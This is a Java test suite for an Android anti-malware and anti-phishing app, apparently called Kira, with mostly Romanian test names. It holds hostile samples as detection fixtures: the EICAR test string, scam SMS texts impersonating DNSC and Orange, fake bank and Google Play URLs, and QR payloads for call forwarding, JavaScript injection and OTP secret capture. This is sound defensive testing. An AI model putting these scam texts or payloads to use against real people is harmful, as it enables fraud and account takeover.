        try { SafeCopy.store(new ByteArrayInputStream(data), t, (byte) 1, 1 << 20, EICAR_SHA); } catch (SafeCopy.CopyException e) { changed = true; }
        check(changed && !t.exists(), "3.0.0: fișier schimbat după scanare: copia e refuzată și ștearsă");
        try { SafeCopy.store(new ByteArrayInputStream(data), t, (byte) 1, 1000, null); } catch (SafeCopy.CopyException e) { big = true; }
        check(big && !t.exists(), "3.0.0: fișier peste limită: nicio copie pe jumătate");

        SafeCopy.Capped c = new SafeCopy.Capped(new ByteArrayInputStream(data), 5000), all = new SafeCopy.Capped(new ByteArrayInputStream(data), data.length);
        check(drain(c).length == 5000 && c.cut && drain(all).length == data.length && !all.cut, "3.0.0: citirea se oprește la limită și spune că mai era ceva");
        boolean longLine = false, much = false;
        try { drain(new SafeCopy.Guarded(new ByteArrayInputStream(new byte[100_000]), 1 << 20, 65536)); } catch (java.io.IOException e) { longLine = true; }
        try { drain(new SafeCopy.Guarded(new ByteArrayInputStream("ab\n".getBytes()), 2, 65536)); } catch (java.io.IOException e) { much = true; }
        check(longLine && much && drain(new SafeCopy.Guarded(new ByteArrayInputStream("ab\ncd\n".getBytes()), 100, 3)).length == 6, "3.0.0: listă uriașă sau cu un rând fără sfârșit: refuzată");

        ContentAnalyzer a = analyzer(assets);
        String eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        check(scanBytes(a, assets, "truc.zip", zip("dosar/", eicar)).isThreat(), "3.0.0: „folder” din ZIP care ascunde date: verificat");
    }

    static void messages300() throws Exception {
        String[] bad = {
            "Buna ziua, va sunam de la DNSC, Directoratul National de Securitate Cibernetica. Pentru a opri frauda va rugam sa ne comunicati CNP-ul si seria de buletin.",
            "DNSC: a fost detectata o frauda pe numele dvs. Sunati urgent la 0312345678.",
            "Orange: contractul dvs expira azi. Pentru prelungirea contractului spuneti operatorului codul primit prin SMS.",
            "Va trimitem codul pentru semnatura electronica, va rog sa-mi comunicati codul primit.",
            "Ai primit un cadou de Craciun! Revendica premiul aici: https://cadou-craciun.top/ro",
        };
        for (String t : bad) { Verdict v = message(t); check(v.level != Verdict.Level.CLEAN && v.riskScore >= 40, "3.0.0 mesaj din valul DNSC: " + t.substring(0, 40) + "… (" + v.level + " " + v.riskScore + ")"); }
        String[] good = {
            "Potrivit DNSC, in luna decembrie au crescut mesajele false cu felicitari de Craciun. Nu deschideti linkuri de la necunoscuti.",
            "Orange: abonamentul tau expira pe 15 ianuarie. Il poti prelungi din aplicatia My Orange sau in orice magazin.",
            "Craciun fericit si un an nou cu sanatate! Va imbratisam, familia Popescu",
            "Digi: factura din decembrie in valoare de 45 lei a fost emisa. Termen de plata 10.01.2027.",
            "Codul tau Vodafone este 482113. Nu il comunica nimanui.",
            "Certificatul dvs. pentru semnatura electronica calificata expira peste 30 de zile. Il puteti reinnoi din contul dvs.",
            "Magazinul nostru are program special de sarbatori: 24 decembrie 9-14, 25-26 decembrie inchis.",
        };
        for (String t : good) { Verdict v = message(t); check(!v.isThreat(), "3.0.0 mesaj normal, fără alarmă: " + t.substring(0, 40) + "… (" + v.level + " " + v.riskScore + " " + v.reasons + ")"); }

        threat("https://google-play.app-store.top/store/apps/details?id=com.tv", "pagină Google Play falsă");
        threat("https://tvtap.example.xyz/store/apps/details?id=com.tvtap.pro", "calea magazinului pe alt site");
        notThreat("https://play.google.com/store/apps/details?id=org.videolan.vlc", "pagina adevărată din Google Play");
    }

    static Verdict qr(String t) { return QrContent.explain(t); }

    static void qr300() throws Exception {
        String url = "https://bancatransilvania-login.com/verify";
        String[] rows = { "1fcb847f", "1059d941", "175a145d", "1759b95d", "174f0f5d", "10475441", "1fd5557f", "1d5300", "105cc9ce", "16932636", "7ccb4a0", "17ad3198", "7711561", "1017bff3", "860310c", "17943165", "ffdea0c", "13ae3ff7", "1e563ad9", "172c3650", "10edc9f7", "1ebf18", "1fce2b5c", "10427311", "174ed3fa", "1746358d", "1743fbfe", "1040d04d", "1fd10a14" };
        int n = rows.length, scale = 5, side = (n + 8) * scale;
        byte[] lum = new byte[side * side];
        for (int y = 0; y < side; y++) for (int x = 0; x < side; x++) {
            int r = y / scale - 4, c = x / scale - 4;
            boolean dark = r >= 0 && c >= 0 && r < n && c < n && (Long.parseLong(rows[r], 16) >> (n - 1 - c) & 1) == 1;
            lum[y * side + x] = (byte) (dark ? 20 : 235);
        }
        List<String> got = QrDecoder.decode(lum, side, side);
        check(got.size() == 1 && url.equals(got.get(0)), "3.0.0: cod QR citit din poză " + got);
        check(LinkAnalyzer.extractUrls(got.isEmpty() ? "" : got.get(0)).size() == 1 && la.analyze(url, false).isThreat(), "3.0.0: linkul din cod e verificat, nu deschis");
        byte[] turned = new byte[side * side];
        for (int y = 0; y < side; y++) for (int x = 0; x < side; x++) turned[x * side + side - 1 - y] = lum[y * side + x];
        check(QrDecoder.decode(turned, side, side).contains(url), "3.0.0: cod QR rotit");
        Shrink big = new Shrink(side * 4, side * 4, side * 3 / 2, side * 3 / 2);       // 3.0.2: the same code in a picture that has to be made smaller
        int[] line = new int[side * 4];
        for (int y = 0; y < side * 4; y++) { for (int x = 0; x < side * 4; x++) line[x] = lum[y / 4 * side + x / 4] & 0xff; big.row(y, line); }
        check(QrDecoder.decode(big.done(), side * 3 / 2, side * 3 / 2).contains(url), "3.0.2: cod QR citit dintr-o poză micșorată");
        java.util.Arrays.fill(lum, (byte) 200);
        check(QrDecoder.decode(lum, side, side).isEmpty() && QrDecoder.decode(new byte[4], 2, 2).isEmpty(), "3.0.0: poză fără cod: nimic");

        check(qr("2@" + new String(new char[60]).replace('\0', 'a') + ",x,y").isThreat() && qr("otpauth://totp/x?secret=ABC").isThreat() && qr("tel:*21*0722000000#").isThreat() && qr("javascript:alert(1)").isThreat(),
            "3.0.0: coduri QR care îți iau contul sau redirecționează apelurile: Suspect");
        Verdict wifi = qr("WIFI:T:WPA;S:Acasa;P:secreta123;;"), pay = qr("BCD\n002\n1\nSCT\n\nIon Pop\nRO49AAAA1B31007593840000\nEUR10");
        check(!wifi.isThreat() && !wifi.reasons.toString().contains("secreta123") && !wifi.target.contains("secreta123"), "3.0.0: Wi-Fi: numele rețelei, fără parolă " + wifi.target);
        check(!pay.isThreat() && pay.reasons.toString().contains("Ion Pop"), "3.0.0: cod de plată: arată către cine");
        check(qr("https://www.bcr.ro/") == null, "3.0.0: un link obișnuit e lăsat verificării de linkuri");
    }

    static void check(boolean ok, String name) {
        if (ok) { passed++; System.out.println("  ok  " + name); }
        else { failed++; failures.add(name); System.out.println("  XX  " + name); }
    }

    // ------------------------------------------------------------------ 2.8.0: 7z and RAR

    /** Real archives made by 7z and rar (tools/tests/make_archives.sh): every file inside must come out identical. */
    static void archives280(File assets, File root) throws Exception {
        java.util.Map<String, byte[]> arc = new java.util.LinkedHashMap<String, byte[]>();
        java.util.Map<String, String> md5 = new java.util.HashMap<String, String>();
        for (String l : java.nio.file.Files.readAllLines(new File(root, "tools/tests/archives.tsv").toPath(), StandardCharsets.UTF_8)) {
            String[] p = l.split("\t");
            if (p.length == 2) arc.put(p[0], java.util.Base64.getDecoder().decode(p[1])); else if (p.length == 3) md5.put(p[2], p[1]);
        }
        for (String n : new String[]{"lzma.7z", "lzma2.7z", "bcj2.7z", "delta.7z", "rar5.rar", "rar5solid.rar", "rar4.rar", "rar4solid.rar"}) {
            java.util.Map<String, String> got = unpack(arc.get(n), null);
            int ok = 0;
            for (String f : md5.keySet()) if (md5.get(f).equals(got.get(f))) ok++;
            check(ok == md5.size() && ok >= 6, "2.8.0: " + n + ": toate fișierele ies identice (" + ok + "/" + md5.size() + ")");
        }
        ContentAnalyzer a = analyzer(assets);
        for (String n : new String[]{"lzma2.7z", "rar4solid.rar", "rar5solid.rar", "imbricat.7z"}) {
            Verdict v = scanBytes(a, assets, n, arc.get(n));
            check(v.level == Verdict.Level.MALWARE && v.confirmed && v.status == Verdict.Status.FULL, "2.8.0: virusul de test din " + n + " este găsit " + v.level + " " + v.status);
        }
        for (String n : new String[]{"parola.7z", "ascuns.7z", "rar5parola.rar", "rar5ascuns.rar", "rar4ascuns.rar"}) {
            Verdict v = scanBytes(a, assets, n, arc.get(n));
            check(v.status == Verdict.Status.PARTIAL && hasReason(v, "parolă") && !"Curat".equals(v.levelText()), "2.8.0: " + n + ": spune că are parolă, nu „Curat”");
        }
        Verdict pp = scanBytes(a, assets, "ppmd.7z", arc.get("ppmd.7z"));
        check(pp.status == Verdict.Status.PARTIAL && hasReason(pp, "PPMd"), "2.8.0: compresie rară (PPMd): analiză parțială, cu motivul " + pp.reasons);

        // damaged files: an error message, never a crash, an endless loop or a silent "Curat"
        java.util.Random r = new java.util.Random(280);
        int bad = 0, n = 0; String first = "";
        for (String name : arc.keySet()) for (int k = 0; k < 60; k++) {
            byte[] d = arc.get(name).clone();
            for (int i = 0; i <= r.nextInt(4); i++) d[8 + r.nextInt(k % 2 == 0 ? Math.min(d.length - 8, 120) : d.length - 8)] = (byte) r.nextInt();
            if (k % 7 == 0) d = java.util.Arrays.copyOf(d, 9 + r.nextInt(d.length - 9));
            n++;
            try { unpack(d, null); } catch (java.io.IOException e) { /* fine */ } catch (Throwable t) { bad++; first = name + ": " + t; }
        }
        check(bad == 0, "2.8.0: " + n + " arhive stricate intenționat, nicio blocare " + first);
    }

    /** Files inside → MD5 ("ERR" when one cannot be read). */
    static java.util.Map<String, String> unpack(byte[] d, String unused) throws Exception {
        File f = File.createTempFile("kira-arhiva", ".bin");
        java.nio.file.Files.write(f.toPath(), d);
        java.util.Map<String, String> out = new java.util.LinkedHashMap<String, String>();
        try (ArchiveSource s = ArchiveSource.open(f, d[0] == '7' ? "7z" : "RAR")) {
            byte[] b = new byte[32768]; long total = 0;
            while (s.next() && out.size() < 5000) {
                if (s.directory) continue;
                java.security.MessageDigest m = java.security.MessageDigest.getInstance("MD5");
                String res = s.unreadable == null ? null : "ERR";
                if (res == null) try { for (int k; (k = s.read(b)) > 0 && total < 50_000_000; total += k) m.update(b, 0, k); } catch (java.io.IOException e) { res = "ERR"; }
                out.put(s.name.startsWith("./") ? s.name.substring(2) : s.name, res == null ? Hashing.hex(m.digest()) : res);
            }
        } finally { f.delete(); }
        return out;
    }

    // ------------------------------------------------------------------ 2.8.0: impostors, hidden code, relatives, versions, install chain, data places

    static List<String> list(String... s) { return java.util.Arrays.asList(s); }

    static File tempZip(Object... nameAndData) throws Exception {
        File f = File.createTempFile("kira-apk", ".apk");
        f.deleteOnExit();
        java.nio.file.Files.write(f.toPath(), zip(nameAndData));
        return f;
    }

    /** Dex with real methods: one class per name, method i of class c has a body derived from seed(c, i). */
    static byte[] codeDex(String[] classes, int methodsEach, long[][] seeds) {
        java.io.ByteArrayOutputStream o = new java.io.ByteArrayOutputStream();
        int n = classes.length, strOff = 0x70, typeOff = strOff + 4 * n, clsOff = typeOff + 4 * n, dataOff = clsOff + 32 * n;
        byte[] head = new byte[dataOff];
        System.arraycopy("dex\n035\0".getBytes(StandardCharsets.US_ASCII), 0, head, 0, 8);
        putInt(head, 0x38, n); putInt(head, 0x3C, strOff); putInt(head, 0x40, n); putInt(head, 0x44, typeOff); putInt(head, 0x60, n); putInt(head, 0x64, clsOff);
        for (int c = 0; c < n; c++) {
            putInt(head, strOff + 4 * c, dataOff + o.size()); putInt(head, typeOff + 4 * c, c); putInt(head, clsOff + 32 * c, c);
            byte[] s = classes[c].getBytes(StandardCharsets.US_ASCII);
            o.write(s.length); o.write(s, 0, s.length); o.write(0);
        }
        for (int c = 0; c < n; c++) {
            int[] at = new int[methodsEach];
            for (int m = 0; m < methodsEach; m++) {
                while ((dataOff + o.size()) % 4 != 0) o.write(0);
                at[m] = dataOff + o.size();
                java.util.Random r = new java.util.Random(seeds[c][m]);
                int units = 20 + r.nextInt(20);
                byte[] code = new byte[16 + 2 * units];
                putInt(code, 12, units);
                for (int i = 0; i < units; i++) code[16 + 2 * i] = (byte) (0x7b + r.nextInt(0x90 - 0x7b));   // one-unit arithmetic instructions
                o.write(code, 0, code.length);
            }
            putInt(head, clsOff + 32 * c + 24, dataOff + o.size());
            uleb(o, 0); uleb(o, 0); uleb(o, methodsEach); uleb(o, 0);
            for (int m = 0; m < methodsEach; m++) { uleb(o, 1); uleb(o, 0); uleb(o, at[m]); }
        }
        byte[] out = java.util.Arrays.copyOf(head, head.length + o.size());
        System.arraycopy(o.toByteArray(), 0, out, head.length, o.size());
        return out;
    }
    static void uleb(java.io.ByteArrayOutputStream o, int v) { while (v > 127) { o.write(v & 127 | 128); v >>>= 7; } o.write(v); }

    static long[][] seeds(int classes, int methods, int changed, long base) {
        long[][] s = new long[classes][methods];
        for (int i = 0; i < classes * methods; i++) s[i / methods][i % methods] = i < changed ? base * 1000 + i : i;
        return s;
    }

    static void cases280(File assets) throws Exception {
        // impostors
        KnownApps ka;
        try (InputStream in = new FileInputStream(new File(assets, "lists/known_apps.txt"))) { ka = new KnownApps(in); }
        check(ka.size() >= 100, "2.8.0: lista aplicațiilor cunoscute se citește (" + ka.size() + ")");
        String fake = "ab" + "0".repeat(62);
        KnownApps.App bcr = ka.byPackage("ro.bcr.georgego");
        check(ka.check(bcr.pkg, "George", bcr.certs).kind == KnownApps.Kind.GENUINE, "2.8.0: George adevărat (semnătura BCR) e recunoscut");
        KnownApps.Result re = ka.check(bcr.pkg, "George", list(fake));
        check(re.kind == KnownApps.Kind.RESIGNED && re.impostor() && re.points() >= 80, "2.8.0: George semnat de altcineva: impostor");
        check(ka.check("com.x.y", "BT Pay", list(fake)).kind == KnownApps.Kind.SAME_NAME, "2.8.0: alt pachet cu numele BT Pay: impostor");
        check(ka.check("com.x.y", "\u0412\u0421R", list(fake)).impostor(), "2.8.0: „BCR” scris cu litere chirilice: impostor");
        check(ka.check("com.x.y", "What\u200Bs\u00C0pp", list(fake)).impostor(), "2.8.0: WhatsApp cu semne ascunse și accente: impostor");
        check(ka.check("com.x.y", "BCR Actualizare securitate", list(fake)).kind == KnownApps.Kind.NAME_PLUS, "2.8.0: „BCR Actualizare securitate”: impostor");
        check(ka.check("com.whatsap", "Chat", list(fake)).kind == KnownApps.Kind.LOOKALIKE_PACKAGE, "2.8.0: com.whatsap: imită pachetul real");
        for (String[] ok : new String[][]{{"org.example.notes", "Notițele mele"}, {"org.fdroid.fdroid", "F-Droid"}, {"com.example.bolt", "Bolt Screw Calculator"}, {"ro.example.meteo", "Vremea"},
            {"com.kira.exemplu", "Calculator"}, {"org.example.wa", "Stickere pentru WhatsApp"}, {"com.example.bank", "Banca de alimente"}})
            check(!ka.check(ok[0], ok[1], list(fake)).impostor(), "2.8.0: „" + ok[1] + "” nu e luată drept impostor");
        java.lang.reflect.Field ff = KnownApps.class.getDeclaredField("FROM"), ft = KnownApps.class.getDeclaredField("TO");
        ff.setAccessible(true); ft.setAccessible(true);
        check(((String) ff.get(null)).length() == ((String) ft.get(null)).length(), "2.8.0: tabelul de litere asemănătoare are perechi complete");

        // relatives: the same code with new names is recognised, other code is not
        String[] c1 = {"Lcom/bad/a;", "Lcom/bad/b;"}, c2 = {"Lnet/other/x;", "Lnet/other/y;"};
        CodePrint p1 = CodePrint.of(tempZip("classes.dex", codeDex(c1, 60, seeds(2, 60, 0, 1)))), same = CodePrint.of(tempZip("classes.dex", codeDex(c2, 60, seeds(2, 60, 4, 2)))),
            other = CodePrint.of(tempZip("classes.dex", codeDex(c2, 60, seeds(2, 60, 120, 3))));
        check(p1 != null && p1.similarity(same) >= CodePrint.SAME_FAMILY, "2.8.0: același cod cu alte nume și 4 funcții schimbate: rudă (" + (p1 == null ? "?" : p1.similarity(same)) + ")");
        check(p1 != null && p1.similarity(other) < 0.2, "2.8.0: cod diferit: nu e rudă");
        CodePrint.Book book = new CodePrint.Book();
        book.load(new ByteArrayInputStream((p1.hex() + "|Familia Test\n# comentariu\nstricat|x\n").getBytes(StandardCharsets.UTF_8)));
        check(book.size() == 1 && book.best(same) != null && book.best(same).family() && book.best(other) == null, "2.8.0: cartea de amprente găsește familia");
        check(CodePrint.of(tempZip("classes.dex", codeDex(c1, 5, seeds(2, 5, 0, 1)))) == null, "2.8.0: prea puțin cod ca să fie comparat");

        // hidden code
        byte[] rnd = new byte[100_000]; new java.util.Random(5).nextBytes(rnd); rnd[0] = 1;
        PackerDetector.Result h = PackerDetector.scan(list2(tempZip("classes.dex", codeDex(new String[]{"Lcom/shell/App;"}, 3, seeds(1, 3, 0, 1)), "assets/date.bin", rnd)),
            list("com.shell.App", "com.real.Main", "com.real.Sms", "com.real.Overlay"));
        check(h.codeHidden() && h.missing == 3 && "assets/date.bin".equals(h.payload), "2.8.0: cod criptat și componente lipsă: găsit");
        check(PackerDetector.lines(h, true).get(0).suspicious && !PackerDetector.lines(h, false).get(0).suspicious, "2.8.0: codul ascuns e Suspect doar împreună cu acces sensibil");
        check(PackerDetector.Result.decode(h.encode()).missing == 3 && PackerDetector.Result.decode("x") == null, "2.8.0: rezultatul se păstrează corect");
        PackerDetector.Result clean = PackerDetector.scan(list2(tempZip("classes.dex", codeDex(new String[]{"Lcom/ok/Main;"}, 3, seeds(1, 3, 0, 1)), "assets/a.png", rnd)), list("com.ok.Main"));
        check(!clean.any() && PackerDetector.lines(clean, true).isEmpty(), "2.8.0: aplicație normală: nimic ascuns");
        check(PackerDetector.scan(list2(tempZip("classes.dex", codeDex(c1, 3, seeds(2, 3, 0, 1)), "assets/logo.png", codeDex(c2, 30, seeds(2, 30, 0, 1)))), list("com.bad.a")).disguised != null, "2.8.0: cod deghizat în imagine: găsit");
        for (String[] c : new String[][]{{"assets/heliumcore/helium_standalone.dex.force-store", ""}, {"assets/x.dex", ""}, {"assets/x.dex.png", "!"}, {"assets/x.dex.dat", "!"}, {"assets/force-store", "!"}})
            check((PackerDetector.scan(list2(tempZip("classes.dex", codeDex(c1, 3, seeds(2, 3, 0, 1)), c[0], codeDex(c2, 30, seeds(2, 30, 0, 1)))), list("com.bad.a")).disguised != null) == !c[1].isEmpty(),
                "3.0.2: " + c[0] + (c[1].isEmpty() ? ": cod cu nume deschis, fără alarmă" : ": tot deghizat"));
        KnownApps ig; try (InputStream in = new FileInputStream(new File(assets, "lists/known_apps.txt"))) { ig = new KnownApps(in); }
        KnownApps.App insta = ig.byPackage("com.instagram.android");
        AppRules.Result own = AppRules.judge(java.util.Arrays.asList(hit("Kira_Android_Hidden_Dex_Payload", "info")), new AppRules.Facts());
        check(!own.info.isEmpty() && own.codeSign(), "3.0.4: cod încărcat din memorie, producător neconfirmat: spus ca înainte");
        own.genuine();
        check(own.info.isEmpty() && own.lines.isEmpty() && !own.codeSign() && own.notes.size() == 1, "3.0.4: același cod la Instagram adevărat: doar o notă, fără Atenție");
        AppRules.Facts sly = new AppRules.Facts(); sly.hidden = true;
        AppRules.Result bad = AppRules.judge(java.util.Arrays.asList(hit("MINER_XMRIG", "malware")), sly);
        bad.genuine();
        check(!bad.lines.isEmpty(), "3.0.4: regulile grave rămân și la semnătura bună");
        PackerDetector.Result hid = new PackerDetector.Result(); hid.disguised = "assets/a.png"; hid.packer = "X";
        check(PackerDetector.unlessGenuine(hid, ig.check(insta.pkg, "Instagram", insta.certs).kind) == null, "3.0.4: Instagram cu semnătura Meta: fără alarmă pentru cod");
        check(PackerDetector.unlessGenuine(hid, ig.check(insta.pkg, "Instagram", list("00aa")).kind) == hid, "3.0.4: Instagram cu altă semnătură: verificat ca înainte");
        check(PackerDetector.unlessGenuine(hid, ig.check("com.bad.a", "Lanternă", list("00aa")).kind) == hid, "3.0.4: aplicație necunoscută: verificată ca înainte");
        hid.tampered = "t";
        PackerDetector.Result jan = PackerDetector.unlessGenuine(hid, KnownApps.Kind.GENUINE);
        check(jan != null && jan.tampered != null && jan.disguised == null, "3.0.4: arhivă modificată: semnalată chiar și cu semnătura bună");
        byte[] tz = zip("AndroidManifest.xml", "x", "classes.dex", "y");
        for (int i = 0; i < tz.length - 4; i++) if (tz[i] == 'P' && tz[i + 1] == 'K' && tz[i + 2] == 1 && tz[i + 3] == 2) { tz[i + 8] |= 1; break; }
        File tf = File.createTempFile("kira-apk", ".apk"); tf.deleteOnExit(); java.nio.file.Files.write(tf.toPath(), tz);
        check(PackerDetector.tampering(tf) != null && PackerDetector.tampering(tempZip("AndroidManifest.xml", "x")) == null, "2.8.0: APK stricat intenționat ca să nu poată fi analizat: găsit");

        // versions
        AppHistory.Snapshot v1 = new AppHistory.Snapshot(), v2 = new AppHistory.Snapshot();
        v1.code = 1; v1.name = "1.0"; v1.perms.add("android.permission.INTERNET"); v2.code = 2; v2.name = "2.0"; v2.a11y = true;
        v2.perms.add("android.permission.READ_SMS"); v2.perms.add("android.permission.RECEIVE_SMS");
        AppHistory.Diff d = AppHistory.compare(v1, AppHistory.Snapshot.decode(v2.encode()));
        check(d.changes.size() == 2 && d.points == 50 && d.text(v1).contains("1.0"), "2.8.0: versiune nouă cu Accesibilitate și SMS: semnalat " + d.changes);
        check(AppHistory.compare(v2, v1).changes.isEmpty() && AppHistory.compare(null, v1).changes.isEmpty(), "2.8.0: mai puține drepturi sau prima instalare: nimic de spus");

        // install chain
        InstallChain.Facts f = new InstallChain.Facts();
        f.sideloaded = true; f.filePath = "/storage/emulated/0/Android/media/com.whatsapp/WhatsApp/Media/x.apk"; f.a11yOn = true; f.a11yAfterMin = 4; f.hidden = true;
        InstallChain.Result ch = InstallChain.judge(f);
        check(ch.suspicious() && ch.text().contains("WhatsApp") && ch.text().contains("după 4 minute"), "2.8.0: WhatsApp, Accesibilitate după 4 minute, fără iconiță: lanț de troian");
        InstallChain.Facts g = new InstallChain.Facts(); g.sideloaded = true; g.filePath = "/storage/emulated/0/Download/app.apk"; g.notifOn = true;
        check(!InstallChain.judge(g).suspicious() && !InstallChain.judge(g).notable(), "2.8.0: APK descărcat (de ex. F-Droid) cu acces la notificări: fără alarmă");
        f.sideloaded = false;
        check(InstallChain.judge(f).steps.isEmpty(), "2.8.0: aplicație din magazin: fără lanț");

        // where the data goes
        TrackerDetector td;
        try (InputStream a = new FileInputStream(new File(assets, "lists/trackers.txt")); InputStream b = new FileInputStream(new File(assets, "lists/data_places.txt"))) { td = new TrackerDetector(a, b); }
        TrackerDetector.Result tr = td.scanDex(fakeDex("Lcom/appsflyer/AppsFlyerLib;", "Lru/dgis/sdk/Map;", "Lio/rong/imlib/RongIMClient;", "Lcom/ogury/sdk/X;", "Lco/ogury/ads/X;",
            "https://s3.ru-1.storage.selcdn.ru/x", "https://notselectel.ru.example.org/", "Vezi selectel"));
        DataPlaces dp = DataPlaces.of(td, tr, list("events.appsflyer.com", "necunoscut.example"));
        String t = dp.text(), hl = dp.headline();
        check(tr.found.size() == 2 && tr.services.size() == 2, "2.8.0: hărțile și mesageria nu sunt numărate ca urmăritori " + tr.found + tr.services.keySet());
        check(hl.contains("Israel (AppsFlyer)") && hl.contains("Rusia (2GIS)") && hl.contains("China (RongCloud)") && !hl.contains("Selectel"), "2.8.0: unde pot ajunge datele: " + hl);
        check(t.contains("a căutat events.appsflyer.com") && t.contains("Selectel, Rusia: adresa s3.ru-1.storage.selcdn.ru") && t.contains("Ogury, țara neconfirmată"), "2.8.0: raportul separă ce a văzut, ce e în cod și ce e doar scris");
        check(t.indexOf("Căutate cu adevărat") < t.indexOf("Cod al firmei") && t.contains("nu neapărat locul serverului"), "2.8.0: raportul spune limitele");
        check(DataPlaces.of(td, td.scanDex(fakeDex("Lcom/ok/Main;")), null).headline() == null, "2.8.0: aplicație fără firme cunoscute: niciun rând în plus");
        for (String host : new String[]{"s0.2mdn.net", "www.googletagservices.com", "trk.pinterest.com"}) check(td.forDomain(host) != null && td.companyOf(host).country != null, "3.0.4: " + host + ": reclame sau urmărire, cu firmă");
        for (String host : new String[]{"redirector.gvt1.com", "redirector.gvt1-cn.com", "www.recaptcha.net", "api.pinterest.com", "i.pinimg.com"}) check(td.forDomain(host) == null && td.companyOf(host) != null, "3.0.4: " + host + ": serviciu cu firmă, nu urmăritor");
        check(td.companyOf("selectel.ru.evil.com") == null, "2.8.0: domeniu care doar conține numele: nu se potrivește");
        java.util.Set<String> names = new java.util.HashSet<String>();
        for (TrackerDetector.Tracker x : td.all()) names.add(x.name);
        for (String l : java.nio.file.Files.readAllLines(new File(assets, "lists/data_places.txt").toPath(), StandardCharsets.UTF_8)) {
            if (l.isEmpty() || l.startsWith("#")) continue;
            String[] p = l.split("\\|", -1);
            if (p.length != 5 || p[2].trim().isEmpty() || p[3].trim().isEmpty() && p[4].trim().isEmpty() && !names.contains(p[0].trim())) check(false, "2.8.0: linie greșită în data_places.txt: " + l);
        }
    }

    // ------------------------------------------------------------------ 3.0.2: web filter, program links, big pictures

    static void version302() throws Exception {
        byte[] q = DnsWire.query("Test.Example.com", 0x1234), pkt = new byte[28 + q.length + 11];
        check("test.example.com".equals(DnsWire.qname(q, 0, q.length)), "3.0.2: DNS: numele din întrebare");
        System.arraycopy(new byte[]{0x45, 0, 0, 0, 0, 0, 0, 0, 64, 17, 0, 0, 10, 111, (byte) 222, 1, 10, 111, (byte) 222, 2, 0x30, 0x39, 0, 53}, 0, pkt, 0, 24);
        System.arraycopy(q, 0, pkt, 28, q.length); pkt[28 + 11] = 1;       // with an EDNS record after the question
        byte[] a = DnsWire.answer(pkt, 28, q.length + 11, DnsWire.SERVFAIL);
        check(a.length == q.length && a[0] == 0x12 && a[1] == 0x34 && (a[2] & 0x80) != 0 && (a[3] & 15) == 2 && a[5] == 1 && a[11] == 0, "3.0.2: DNS: răspuns „încearcă din nou”, fără resturi");
        check((DnsWire.answer(q, 0, q.length, DnsWire.NXDOMAIN)[3] & 15) == 3 && DnsWire.answer(new byte[12], 0, 12, 2).length == 12, "3.0.2: DNS: site blocat, întrebare goală");
        byte[] w = DnsWire.wrap(pkt, 20, a, a.length);
        int sum = 0; for (int i = 0; i < 20; i += 2) sum += (w[i] & 0xff) << 8 | w[i + 1] & 0xff;
        while (sum >> 16 != 0) sum = (sum & 0xffff) + (sum >> 16);
        check(sum == 0xffff && w[15] == 2 && w[19] == 1 && w[21] == 53 && w[22] == 0x30 && w[23] == 0x39 && w.length == 28 + a.length, "3.0.2: DNS: pachetul se întoarce la aplicația care a întrebat");

        final java.net.InetAddress lo = java.net.InetAddress.getByName("127.0.0.1");
        try (final java.net.DatagramSocket server = new java.net.DatagramSocket(0, lo); java.net.DatagramSocket c = new java.net.DatagramSocket(); java.net.DatagramSocket mute = new java.net.DatagramSocket(0, lo)) {
            Thread t = new Thread(() -> { try {
                java.net.DatagramPacket p = new java.net.DatagramPacket(new byte[600], 600); server.receive(p);
                byte[] r = java.util.Arrays.copyOf(p.getData(), p.getLength()), wrong = r.clone(); wrong[0]++;
                server.send(new java.net.DatagramPacket(wrong, wrong.length, p.getSocketAddress())); r[2] |= 0x80;
                server.send(new java.net.DatagramPacket(r, r.length, p.getSocketAddress()));
            } catch (Exception ignored) {} });
            t.start();
            byte[] r = DnsWire.exchange(c, new java.net.InetSocketAddress(lo, server.getLocalPort()), pkt, 28, q.length, 3000);
            check(r != null && r[0] == 0x12 && (r[2] & 0x80) != 0 && r.length == q.length, "3.0.2: DNS: răspunsul cu alt număr e ignorat, cel bun e luat");
            long at = System.nanoTime();
            try (java.net.DatagramSocket c2 = new java.net.DatagramSocket()) { r = DnsWire.exchange(c2, new java.net.InetSocketAddress(lo, mute.getLocalPort()), q, 0, q.length, 300); }
            check(r == null && System.nanoTime() - at < 2_000_000_000L, "3.0.2: DNS: server mut: renunță la timp");
        }
        check(DnsWire.rank(true, false, true) > DnsWire.rank(false, true, false) && DnsWire.rank(false, true, true) > DnsWire.rank(false, false, false) && DnsWire.rank(false, true, false) > DnsWire.rank(false, true, true),
            "3.0.3: DNS: rețeaua folosită de telefon înaintea celorlalte");
        check(DnsWire.detour("_dns.resolver.arpa") && DnsWire.detour("use-application-dns.net") && !DnsWire.detour("example.com") && !DnsWire.detour("2.0.0.10.in-addr.arpa") && !DnsWire.detour(null), "3.0.3: DNS: ocolirea filtrului");
        check("EPERM".equals(DnsWire.reason(new java.io.IOException("x", new Exception("sendto failed: EPERM (Operation not permitted)")))) && "IOException".equals(DnsWire.reason(new java.io.IOException())), "3.0.3: DNS: codul erorii");
        check("IPv4 local".equals(DnsWire.kind(java.net.InetAddress.getByName("192.168.1.1"))) && "IPv6 link-local".equals(DnsWire.kind(java.net.InetAddress.getByName("fe80::1")))
            && "IPv6 local".equals(DnsWire.kind(java.net.InetAddress.getByName("fd00::1"))) && "IPv4 public".equals(DnsWire.kind(java.net.InetAddress.getByName("9.9.9.9"))), "3.0.3: DNS: felul serverului, fără adresă");
        DnsHealth h = new DnsHealth(); boolean early = false;
        for (int i = 0; i < 30; i++) early |= h.fail(1000 + i * 100);
        check(!early && h.fail(20_000), "3.0.2: filtrul se declară mort doar după mai multe secunde fără niciun răspuns");
        h.ok(); check(!h.fail(40_000) && !h.fail(60_000), "3.0.2: un singur răspuns bun o ia de la capăt");

        for (String u : new String[]{"https://site-oarecare.ro/dl/setup.exe", "https://exemplu.net/a/joc.jar"})
            check(la.analyze(u, false).level == Verdict.Level.INFO, "3.0.2: link direct spre un program: Atenție " + u);
        for (String u : new String[]{"https://www.whois.com/whois/exemplu.com", "https://site-oarecare.ro/dl/manual.pdf", "https://www.microsoft.com/x/setup.exe"})
            check(la.analyze(u, false).level == Verdict.Level.CLEAN, "3.0.2: fără alarmă " + u);
        Verdict e = la.analyze("https://secure.eicar.org/eicar.com", false), m = la.analyze("https://www.amtso.org/feature-settings-check-download-of-malware/", false);
